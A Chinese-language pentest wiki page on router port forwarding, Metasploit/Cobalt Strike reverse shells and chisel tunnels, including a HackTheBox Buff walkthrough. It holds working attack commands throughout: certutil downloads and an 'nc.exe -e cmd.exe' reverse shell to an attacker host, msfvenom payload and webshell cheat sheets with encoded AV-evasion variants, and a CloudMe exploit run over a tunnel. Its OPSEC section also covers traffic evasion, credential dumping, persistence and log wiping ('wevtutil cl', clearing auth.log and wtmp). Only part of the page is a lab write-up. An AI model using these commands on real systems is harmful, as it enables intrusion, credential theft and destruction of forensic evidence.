---
title: 路由器端口转发与 chisel TCP 隧道在内网渗透中的实战应用
description: 系统梳理路由器虚拟服务器配置原理、端口转发在内网渗透中的实战场景，结合 Metasploit 正向/反向 Shell 与 Cobalt Strike
  会话传递的完整攻击链复现；重点补充 chisel 工具实现 TCP 隧道端口转发的实战案例，关联 HackTheBox Buff 靶机中转发 CloudMe 127.0.0.1:8888
  服务的完整操作流程，涵盖 TP-LINK 虚拟服务器设置、Bind Shell 与 Reverse Shell 原理对比、msfvenom 生成载荷、多级端口映射穿透
  NAT 等核心技术。
category: program-analysis
tags:
- 端口转发
- 内网渗透
- 虚拟服务器
- TP-LINK
- Metasploit
- Bind Shell
- Reverse Shell
- Cobalt Strike
- NAT 穿透
- 后渗透
- chisel
- TCP隧道
- HackTheBox
- Buff
- CloudMe
- 提权
date: '2024-01-15'
updated: '2026-11-18'
---

## 概述

本页面沉淀自 0w1Club 微信归档文章《一次内网渗透端口转发引发的思考》与 HackTheBox Buff 靶机实战复现，系统记录**路由器虚拟服务器（端口转发）与 chisel TCP 隧道在内网渗透中的实战应用**。文章通过模拟环境演示：外网 IP 可能仅为路由器出口，内部通过端口映射将不同操作系统的服务暴露至公网，导致单纯根据外网 IP 判断目标系统不可靠。实战涵盖 TP-LINK 路由器配置、Metasploit 正向/反向 Shell 原理与载荷生成、Cobalt Strike 会话传递、多级端口映射穿透 NAT、**chisel TCP 隧道端口转发**、以及 **HackTheBox Buff 靶机中 CloudMe 127.0.0.1:8888 本地服务转发提权**的完整攻击链。

> **核心洞察**：在内网渗透中，**不能仅凭外网 IP 判断目标操作系统**，必须结合端口服务指纹识别；端口转发是打通「攻击机 ↔ 路由器公网 IP ↔ 内网目标」通信链路的关键基础设施；**chisel 等 TCP 隧道工具可解决目标服务仅监听 127.0.0.1 无法直接访问的难题**，是内网渗透中绕过本地绑定限制的利器。

---

## 模拟环境与网络拓扑

| 角色 | IP 地址 | 说明 |
|------|---------|------|
| 靶场（内网目标） | 192.168.218.130 | 虚拟机内网 IP |
| 攻击机（物理机） | 192.168.0.203 | 本机物理网卡 IP |
| 路由器 LAN 口 | 192.168.1.1 | TP-LINK 默认网关 |
| 路由器 WAN 口 | 公网 IP | 运营商分配的动态/静态公网 IP |

**拓扑逻辑**：
```
攻击机 (公网) → 路由器 WAN:公网端口 → 路由器 NAT/端口转发 → 内网目标:内网端口
```

---

## 路由器虚拟服务器配置实战

### TP-LINK 虚拟服务器设置步骤

1. **登录路由器管理界面** → `转发规则` → `虚拟服务器` → `添加新条目`
2. **核心参数说明**：

| 参数 | 含义 | 示例值 |
|------|------|--------|
| 服务端口 | 外网访问的公网端口 | 8080 |
| 内部端口 | 内网目标服务实际监听端口 | 3000 |
| IP 地址 | 内网目标主机 IP (DHCP 分配) | 192.168.1.106 |
| 协议 | TCP / UDP / ALL | ALL |
| 状态 | 启用/禁用 | 启用 |

3. **典型场景**：将内网 Kali (192.168.1.106) 上运行的 BeEF 框架 (127.0.0.1:3000) 映射至公网 8080 端口

```text
外网访问: http://<公网IP>:8080/ui/panel
   ↓ 路由器 DNAT
内网目标: http://192.168.1.106:3000/ui/panel
```

### 常见问题排查

- **外网访问不通**：检查运营商是否封禁常用端口 (80, 8080, 443 等)，尝试非常用高位端口 (如 31337, 44444)
- **内网服务未监听 0.0.0.0**：确保服务绑定 `0.0.0.0` 而非 `127.0.0.1`，否则路由器转发流量无法到达
- **防火墙拦截**：目标主机本地防火墙 (Windows Defender / iptables) 需放行对应内部端口

---

## 端口转发结合 Metasploit 后渗透实战

### 攻击链概览

```
1. 内网目标执行载荷 → 2. 反向连接至路由器公网IP:映射端口
   ↓                                    ↓
3. 路由器端口转发 → 4. 攻击机 Metasploit Listener 接收会话
   ↓                                    ↓
5. 会话传递至 Cobalt Strike → 6. 后渗透操作 (横向移动、提权、持久化)
```

### 实战配置步骤

#### 路由器端口映射配置

| 映射项 | 外部端口 | 内部IP | 内部端口 | 协议 |
|--------|----------|--------|----------|------|
| MSF Listener | 4444 | 192.168.1.106 (Kali) | 4444 | TCP |
| CS Listener | 8080 | 192.168.1.106 (Kali) | 8080 | TCP |

#### Metasploit 监听器配置

```bash
msfconsole
use exploit/multi/handler
set PAYLOAD windows/meterpreter/reverse_tcp
set LHOST 0.0.0.0          # 监听本机所有接口
set LPORT 4444             # 内部监听端口 (路由器映射的内部端口)
set ExitOnSession false
exploit -j
```

#### Cobalt Strike 监听器配置并派生 Meterpreter

1. CS 创建 Listener：`Payload: windows/beacon_http`、`Host: <公网IP>`、`Port: 8080`
2. 右键 Listener → `Spawn` → `Meterpreter` → 选择上述 MSF Listener
3. 目标执行 CS 生成的 Stager → 上线 CS → 自动派生 Meterpreter 回连 MSF

#### 生成反向 Shell 载荷 (msfvenom)

```bash
# Windows 反向 TCP Meterpreter
msfvenom -p windows/meterpreter/reverse_tcp \
  LHOST=<公网IP> LPORT=4444 -f exe > shell.exe

# Windows 反向 HTTPS Meterpreter (规避流量检测)
msfvenom -p windows/meterpreter/reverse_https \
  LHOST=<公网IP> LPORT=8443 -f exe > shell_https.exe
```

> **关键点**：载荷中的 `LHOST` 填写**路由器公网 IP**，`LPORT` 填写**路由器映射的外部端口**；路由器负责 DNAT 至内网 MSF 监听端口。

---

## 正向 Shell (Bind Shell) 与 反向 Shell (Reverse Shell) 原理对比

### 核心区别

| 维度 | Bind Shell (正向) | Reverse Shell (反向) |
|------|-------------------|----------------------|
| 连接发起方 | 攻击机主动连接目标 | 目标主动连接攻击机 |
| 目标需开放端口 | **是** (监听端口) | 否 (仅出站连接) |
| 攻击机需公网 IP | 否 | **是** (或经端口转发) |
| 穿透防火墙/NAT 能力 | 差 (入站常被拦截) | 强 (出站通常放行) |
| 典型 Payload | `bind_tcp` | `reverse_tcp` / `reverse_https` |
| 适用场景 | 内网横向、目标无出站限制 | 目标处于 NAT/防火墙后、仅允许出站 |

### 通信流程图解

**Bind Shell (正向)**：
```
攻击机 ──TCP SYN──→ 目标:LPORT (目标监听)
攻击机 ←─TCP ACK─── 目标
建立会话，攻击机发送命令，目标执行返回结果
```

**Reverse Shell (反向)**：
```
目标 ──TCP SYN──→ 攻击机:LPORT (攻击机监听)
目标 ←─TCP ACK─── 攻击机
建立会话，目标发送 Shell 流，攻击机交互
```

### Metasploit 常用 Payload 对照

| Payload 路径 | 类型 | 传输层 | 特点 |
|--------------|------|--------|------|
| `windows/meterpreter/bind_tcp` | 正向 | TCP | 需目标开放端口，适合内网直连 |
| `windows/meterpreter/reverse_tcp` | 反向 | TCP | 最稳定、最常用 |
| `windows/meterpreter/reverse_http` | 反向 | HTTP | 流量似合法 Web 请求，适合出站仅允许 80/443 |
| `windows/meterpreter/reverse_https` | 反向 | HTTPS | 加密通信，规避深度包检测 (DPI) |

### 正向 Shell 实战示例 (内网横向)

```bash
# 攻击机生成 Bind Shell 载荷
msfvenom -p windows/meterpreter/bind_tcp LPORT=5555 -f exe > bind_shell.exe

# 目标执行 bind_shell.exe 后，在目标上监听 5555
# 攻击机连接
use exploit/multi/handler
set PAYLOAD windows/meterpreter/bind_tcp
set RHOST <目标内网IP>
set LPORT 5555
exploit
```

> **注意**：Bind Shell 要求目标无主机防火墙拦截入站，或已开放对应端口；实战中**优先使用 Reverse Shell**。

---

## 进阶场景：多级端口转发与隧道链

### 场景：三层内网渗透 (DMZ → 内网核心区 → 业务区)

```
攻击机 (公网)
   │
   ├─→ 路由器A (公网IP: 203.0.113.10) ─DNAT:8080→ DMZ主机:4444 (MSF Listener)
   │
   ├─→ DMZ主机 (10.0.1.5) ─frp/SSH隧道→ 内网核心区跳板 (10.0.2.10)
   │
   └─→ 跳板主机 ─SOCKS代理/端口转发→ 业务区目标 (10.0.3.0/24)
```

### 工具链对比

| 工具 | 模式 | 典型用法 | 关联页面 |
|------|------|----------|----------|
| **frp** | 反向代理/端口映射 | `frpc` 内网穿透至公网 `frps`，支持 TCP/UDP/HTTP/STCP | [[frp内网渗透应用]] |
| **SSH 隧道** | 本地/远程/动态转发 | `ssh -R 8080:127.0.0.1:4444 user@vps` | [[xd-security-internal-network-penetration-notes-day69-70]] |
| **netsh portproxy** | Windows 原生端口转发 | `netsh interface portproxy add v4tov4 listenport=8080 listenaddress=0.0.0.0 connectport=4444 connectaddress=10.0.2.10` | [[http-proxy-tunneling-goproxy-netsh]] |
| **pystinger** | WebShell + SOCKS4 | Web 目录部署 `proxy.php`，内网运行 `stinger_server`，攻击机 `stinger_client` 建立 SOCKS4 | [[pystinger-socks4-proxy-webshell-pivoting]] |
| **Cobalt Strike SMB Beacon** | 命名管道通信 | 无需出站端口，利用 SMB 445 端口横向 | [[cobalt-strike-external-c2-smb-beacon]] |
| **Metasploit 路由/代理** | `route add` / `socks_proxy` | MSF 会话添加路由，开启 SOCKS4a 代理供外部工具使用 | [[metasploit-framework-basics-tutorial]] |
| **chisel** | TCP/UDP 隧道 | 客户端/服务端模式，支持反向隧道、SOCKS5 代理，**解决 127.0.0.1 绑定限制** | 本页面新增章节 |

---

## chisel TCP 隧道端口转发实战案例

### chisel 工具简介

**chisel** 是一个基于 Go 语言编写的快速 TCP/UDP 隧道工具，通过 HTTP 传输，支持客户端/服务端模式、反向隧道、SOCKS5 代理等功能。其核心优势在于：
- 单一二进制文件，跨平台 (Windows/Linux/macOS) 无依赖部署
- 支持**反向隧道**：目标机器作为客户端连接攻击机服务端，将攻击机端口流量转发至目标内网
- **解决 127.0.0.1 绑定限制**：可将攻击机本地端口映射至目标机器的回环地址服务 (如 127.0.0.1:8888)
- 内置加密 (可选) 与压缩，流量特征相对隐蔽

> **项目地址**：https://github.com/jpillora/chisel

### 核心工作原理

```
攻击机 (chisel server)          目标机器 (chisel client)
    │                                │
    │ ←─── TCP 连接 (目标主动连接) ───← │
    │                                │
    │ 监听本地端口 (如 8888)           │ 转发至目标内网 127.0.0.1:8888
    │                                │
    └────────── 流量路由 ────────────┘
```

**关键参数**：
- `server` 模式：`chisel server -p <监听端口> --reverse` (启用反向隧道)
- `client` 模式：`chisel client <服务端IP:端口> R:<本地端口>:<目标IP:目标端口>`
  - `R` 表示反向隧道 (Remote)，将服务端的本地端口流量转发至客户端侧的目标地址

### 典型使用场景对比

| 场景 | 传统路由器端口转发 | chisel 反向隧道 |
|------|-------------------|-----------------|
| 目标服务监听 0.0.0.0 | ✅ 直接可用 | ✅ 可用 |
| 目标服务监听 127.0.0.1 | ❌ 无法访问 | ✅ **完美解决** |
| 目标处于严格出站防火墙后 | ❌ 需入站规则 | ✅ 仅需出站 HTTP/HTTPS |
| 部署复杂度 | 需路由器管理权限 | 单文件部署，无需特权 |
| 适用阶段 | 初始访问/持久化 | **后渗透/横向移动/提权** |

---

## HackTheBox Buff 靶机完整复现流程：CloudMe 127.0.0.1:8888 端口转发提权

> **来源**：0w1Club 微信归档文章《HACKTHEBOX | buff》，靶机 IP：`10.10.10.128`，难度：Easy，OS：Windows

### 信息收集与漏洞利用 (初始立足点)

#### 端口扫描
```bash
ports=$(nmap -p- --min-rate=1000 -T4 10.10.10.128 | grep ^[0-9] | cut -d '/' -f 1 | tr '\n' ',' | sed s/,$//)
nmap -sC -sV -p$ports 10.10.10.128
```
**结果**：开放 7680 (Gym Management Software 1.0 Web 界面) 和 8080 端口。

#### Web 漏洞利用 (RCE → WebShell)
- 识别框架：**Gym Management Software 1.0**
- 搜索 Exploit-DB：找到对应 RCE 漏洞利用代码
- 运行 Exploit 成功反弹 **WebShell** (低权限 `buff\shaun`)

#### 交互式 Shell 升级 (WebShell → CMD Shell)
```bash
# 攻击机搭建 HTTP 服务托管 nc.exe
python3 -m http.server 8000

# 目标机器下载 nc.exe (需支持 -e 参数的 Windows 版本)
certutil -urlcache -split -f http://<攻击机IP>:8000/nc.exe nc.exe

# 反弹 CMD Shell
nc.exe -e cmd.exe <攻击机IP> 4444
```
> **nc.exe 下载源**：https://github.com/int0x33/nc.exe/blob/master/nc.exe

#### 获取用户 Flag
```cmd
type C:\Users\shaun\Desktop\user.txt
```

---

### 权限提升枚举：发现 CloudMe 本地服务

#### 上传 winPEAS 进行本地枚举
```bash
# 攻击机托管 winPEAS.exe
# 目标下载并执行
certutil -urlcache -split -f http://<攻击机IP>:8000/winPEAS.exe winPEAS.exe
winPEAS.exe
```
> **winPEAS 下载源**：https://github.com/carlospolop/privilege-escalation-awesome-scripts-suite/tree/master/winPEAS/winPEASexe/winPEAS/bin/Obfuscated%20Releases

#### 关键发现
- 进程列表中存在 **CloudMe.exe** (版本 1.11.2)
- `netstat -ano` 确认其监听在 **127.0.0.1:8888** (仅本地回环)

```cmd
netstat -ano | findstr 8888
# 输出示例：
# TCP    127.0.0.1:8888         0.0.0.0:0              LISTENING       1234
```

> **漏洞背景**：CloudMe 1.11.2 存在缓冲区溢出漏洞 (CVE-2018-6892 / Exploit-DB 44470)，可实现本地提权至 SYSTEM。但由于服务绑定在 127.0.0.1，**无法从网络直接访问**，需通过端口转发/隧道技术将攻击流量路由至该端口。

---

### chisel 反向隧道实现 127.0.0.1:8888 端口转发

#### 步骤 1：攻击机启动 chisel Server (启用反向隧道)
```bash
# 下载 chisel (Linux 版本)
wget https://github.com/jpillora/chisel/releases/download/v1.8.1/chisel_1.8.1_linux_amd64.gz
gunzip chisel_1.8.1_linux_amd64.gz
chmod +x chisel_1.8.1_linux_amd64

# 启动服务端，监听 8001 端口，启用反向隧道
./chisel_1.8.1_linux_amd64 server -p 8001 --reverse
```

#### 步骤 2：目标机器上传并运行 chisel Client
```cmd
# 目标下载 chisel (Windows 版本)
certutil -urlcache -split -f http://<攻击机IP>:8000/chisel.exe chisel.exe

# 建立反向隧道：将攻击机的 8888 端口转发至目标的 127.0.0.1:8888
chisel.exe client <攻击机IP>:8001 R:8888:127.0.0.1:8888
```

**连接成功标志**：
```
2021/01/01 12:00:00 client: Connected (Latency: 15.234ms)
2021/01/01 12:00:00 client: tunneled: 8888 => 127.0.0.1:8888
```

#### 步骤 3：验证隧道连通性
```bash
# 攻击机本地测试连接
nc -zv 127.0.0.1 8888
# 或
curl -v http://127.0.0.1:8888
```
此时攻击机的 127.0.0.1:8888 相当于直连目标的 CloudMe 服务。

---

### 利用 CloudMe 漏洞实现提权 (SYSTEM)

#### 生成针对 CloudMe 的提权 Payload
```bash
# 使用 msfvenom 生成反向 TCP Meterpreter (x64 Windows)
msfvenom -p windows/x64/meterpreter/reverse_tcp LHOST=<攻击机IP> LPORT=4445 -f exe -o exploit.exe
```
> **注意**：此处 LHOST 填写攻击机真实 IP (非 127.0.0.1)，LPORT 为新的监听端口 (避免冲突)

#### 启动 Metasploit 监听器 (接收提权后的 SYSTEM Shell)
```bash
msfconsole -q -x "use exploit/multi/handler; set PAYLOAD windows/x64/meterpreter/reverse_tcp; set LHOST 0.0.0.0; set LPORT 4445; set ExitOnSession false; exploit -j"
```

#### 执行 CloudMe Exploit (通过 chisel 隧道)
- 将 Exploit-DB 44470 的 Python 脚本适配，目标地址指向 **127.0.0.1:8888** (攻击机本地，经 chisel 转发至目标)
- 或使用现成的 EXE 版本 Exploit，配合生成的 `exploit.exe` 作为二阶段载荷
- 关键点：**Exploit 触发缓冲区溢出 → 执行 Shellcode → 反向连接攻击机 4445 端口 → 获得 SYSTEM 权限 Meterpreter**

```bash
# 示例：使用 Python Exploit (需修改目标为 127.0.0.1:8888)
python3 cloudme_exploit.py --target 127.0.0.1 --port 8888 --payload exploit.exe
```

#### 获取 Root/Administrator Flag
```meterpreter
getuid
# 输出: NT AUTHORITY\SYSTEM

cat C:\Users\Administrator\Desktop\root.txt
```

---

### 完整攻击链总结 (Buff 靶机)

| 阶段 | 技术/工具 | 关键动作 | 权限变化 |
|------|-----------|----------|----------|
| **初始访问** | Gym Management Software 1.0 RCE | Exploit-DB PoC → WebShell | `buff\shaun` (低权限) |
| **Shell 升级** | nc.exe `-e cmd.exe` | 反弹交互式 CMD | `buff\shaun` |
| **本地枚举** | winPEAS.exe | 发现 CloudMe 1.11.2 监听 127.0.0.1:8888 | - |
| **隧道建立** | **chisel 反向隧道** | `R:8888:127.0.0.1:8888` 打通回环服务 | - |
| **提权利用** | CloudMe BoF (CVE-2018-6892) | 经隧道发送 Exploit + msfvenom Payload | **NT AUTHORITY\SYSTEM** |
| **后渗透** | Meterpreter | 导出凭证、持久化、横向移动 | SYSTEM |

> **核心价值**：此案例完美演示了 **chisel 解决「仅监听 127.0.0.1 的高危服务无法远程利用」的经典场景**，是内网渗透中绕过本地绑定限制、实现漏洞远程触发的标准化操作范式。

---

## 实战注意事项与 OPSEC 建议

1. **端口选择策略**
   - 避开运营商常封锁端口：80, 443, 8080, 8000, 21, 22, 23, 3389, 445, 135, 139
   - 推荐高位随机端口：31337, 44444, 55555, 12345 等
   - HTTPS 反向 Shell 优先用 443 (需路由器映射 443→内网 8443)
   - **chisel 服务端端口**建议用非常用高位端口 (如 8001, 9001, 12345)

2. **流量特征规避**
   - 优先使用 `reverse_https` / `reverse_http` 融入正常 Web 流量
   - 结合 [[cobalt-strike-ssl-keystore-evasion]] 替换默认证书
   - 使用 [[c2-redirectors-malleable-c2-profiles]] 部署重定向器隐藏真实 C2
   - **chisel 支持 `--auth` 认证与加密**，生产环境建议启用：`chisel server --auth user:pass -p 8001 --reverse`

3. **会话管理**
   - MSF 设置 `ExitOnSession false` 保持监听
   - CS 与 MSF 会话传递参考 [[xd-security-internal-network-penetration-notes-day71-72]]「会话移交」章节
   - 多会话并行时使用 `sessions -i <ID>` 切换，`background` 后台保持

4. **持久化与凭证**
   - 会话建立后立即执行 `hashdump`、`kiwi` (Mimikatz) 导出凭证 → [[mimikatz-sekurlsa-pth-internals]]
   - 计划任务/注册表/启动项持久化 → [[windows-scheduled-task-persistence-techniques]]、[[schtask-persistence-tool]]
   - 内网横向移动参考 [[jumbo-internal-penetration-cheatsheet]]、[[internal-network-pivoting-techniques]]

5. **日志清理**
   - Windows: `wevtutil cl Security/System/Application`、清除 PowerShell Operational Log
   - Linux: `history -c`、清理 `/var/log/auth.log`、`/var/log/secure`、`lastlog`、`wtmp`
   - 详细溯源对抗参考 [[threat-attribution-tracing-techniques]]、[[xd-security-incident-response-notes]]

---

## 交叉引用与延伸阅读

### 内网渗透核心技术栈
- [[frp内网渗透应用]] — frp 多级隧道、Socks5 代理、RDP 转发、CTFd-Whale 集成
- [[metasploit-framework-basics-tutorial]] — MSF 安装、PostgreSQL 配置、msfvenom 免杀、ProFTPd 实战
- [[cobalt-strike-external-c2-smb-beacon]] — SMB Beacon、External C2、命名管道通信、分布式 C2
- [[jumbo-internal-penetration-cheatsheet]] — 域渗透、横向移动、凭证导出、委派攻击、免杀速查表
- [[internal-network-pivoting-techniques]] — 0x727 Aggressor Script、atexec、PrintSpooler、FRP、SpawnReflectiveC2

### 隧道与代理技术 (新增 chisel 专题)
- [[http-proxy-tunneling-goproxy-netsh]] — goproxy + netsh portproxy 多级 HTTP 代理链
- [[pystinger-socks4-proxy-webshell-pivoting]] — WebShell + SOCKS4 反向代理穿透
- [[xd-security-internal-network-penetration-notes-day69-70]] — Ngrok/Frp/Metasploit 多层代理实战
- [[xd-security-internal-network-penetration-notes-day71-72]] — ICMP/DNS/端口转发隧道、CS↔MSF 会话移交

### 网络基础与信息收集
- [[network-fundamentals-penetration-testing]] — OSI 模型、网络设备、ARP/MAC/IP、DMZ 拓扑
- [[0w1club-week2-wifi-hijacking-arp-spoofing]] — ARP 欺骗、中间人攻击、ettercap 实战
- [[info-gathering-tools-collection]] — 资产测绘、子域名枚举、指纹识别、WAF/CDN 探测全工具链

### 免杀与对抗
- [[cobalt-strike-ssl-keystore-evasion]] — 证书重签名规避指纹识别
- [[c2-redirectors-malleable-c2-profiles]] — 重定向器、Malleable C2 Profile、域名前置
- [[inceptor-av-edr-evasion-framework]] — Shellcode 转换、AMSI/ETW 绕过、Full Unhooking、OLLVM 混淆
- [[memory-scanning-tools-evasion-techniques]] — 内存扫描工具原理、UDRL 规避实测对比

### Windows 提权与漏洞利用
- [[xd-security-privilege-escalation-notes-day58-64]] — Windows/Linux 提权、数据库提权、令牌窃取、脏牛、内核漏洞
- [[cve-2022-0847-dirty-pipe-linux-kernel-privilege-escalation]] — DirtyPipe 内核提权复现
- [[vulnhub-doubletrouble-writeup]] — Shellshock + Dirty COW 完整提权链复现

---

## 附录：常用 msfvenom 命令速查

```bash
# Windows 反向 TCP (最常用)
msfvenom -p windows/meterpreter/reverse_tcp LHOST=<公网IP> LPORT=4444 -f exe -o shell.exe

# Windows 反向 HTTPS (规避 DPI)
msfvenom -p windows/meterpreter/reverse_https LHOST=<公网IP> LPORT=8443 -f exe -o shell_https.exe

# Windows x64 反向 TCP (针对 64 位目标)
msfvenom -p windows/x64/meterpreter/reverse_tcp LHOST=<攻击机IP> LPORT=4445 -f exe -o exploit.exe

# Windows 正向 TCP (内网横向)
msfvenom -p windows/meterpreter/bind_tcp LPORT=5555 -f exe -o bind_shell.exe

# Linux 反向 TCP (ELF)
msfvenom -p linux/x64/meterpreter/reverse_tcp LHOST=<公网IP> LPORT=4444 -f elf -o shell.elf

# WebShell (PHP/JSP/ASP)
msfvenom -p php/meterpreter/reverse_tcp LHOST=<公网IP> LPORT=4444 -f raw -o shell.php
msfvenom -p java/jsp_shell_reverse_tcp LHOST=<公网IP> LPORT=4444 -f raw -o shell.jsp

# 编码/免杀 (示例)
msfvenom -p windows/meterpreter/reverse_tcp LHOST=<公网IP> LPORT=4444 \
  -e x86/shikata_ga_nai -i 5 -f exe -o encoded_shell.exe
```

## 附录：chisel 快速参考卡

```bash
# 服务端 (攻击机) - 启用反向隧道
chisel server -p 8001 --reverse
# 可选：添加认证与加密
chisel server --auth user:pass -p 8001 --reverse

# 客户端 (目标机) - 建立反向隧道
# 语法: R:<服务端本地端口>:<目标侧目标IP:目标端口>
chisel client <攻击机IP>:8001 R:8888:127.0.0.1:8888

# 客户端 - 正向隧道 (将目标本地端口暴露至服务端)
# 语法: <目标本地端口>:<服务端侧目标IP:目标端口>
chisel client <攻击机IP>:8001 1080:127.0.0.1:1080

# 客户端 - SOCKS5 代理 (服务端侧建立 SOCKS5)
chisel client <攻击机IP>:8001 R:socks

# 查看帮助
chisel --help
```

---

## 更新日志

| 日期 | 版本 | 变更摘要 |
|------|------|----------|
| 2024-01-15 | 1.0 | 初始版本：沉淀 TP-LINK 虚拟服务器配置、正/反向 Shell 原理、MSF+CS 实战链、多级隧道技术栈 |
| 2026-11-15 | 2.0 | **重大更新**：新增 chisel TCP 隧道工具专题、HackTheBox Buff 靶机 CloudMe 127.0.0.1:8888 端口转发提权完整复现流程、chisel 反向隧道原理与参数详解、攻击链总结表、chisel 快速参考卡；补充交叉引用至内网渗透、提权、隧道技术相关页面 |

## 来源

- [226安全团队-201805-202103_39](../sources/226安全团队-201805-202103_39.md)
- 0w1Club 微信归档文章《HACKTHEBOX | buff》
- [3072-201906-202301_17](../sources/3072-201906-202301_17.md)
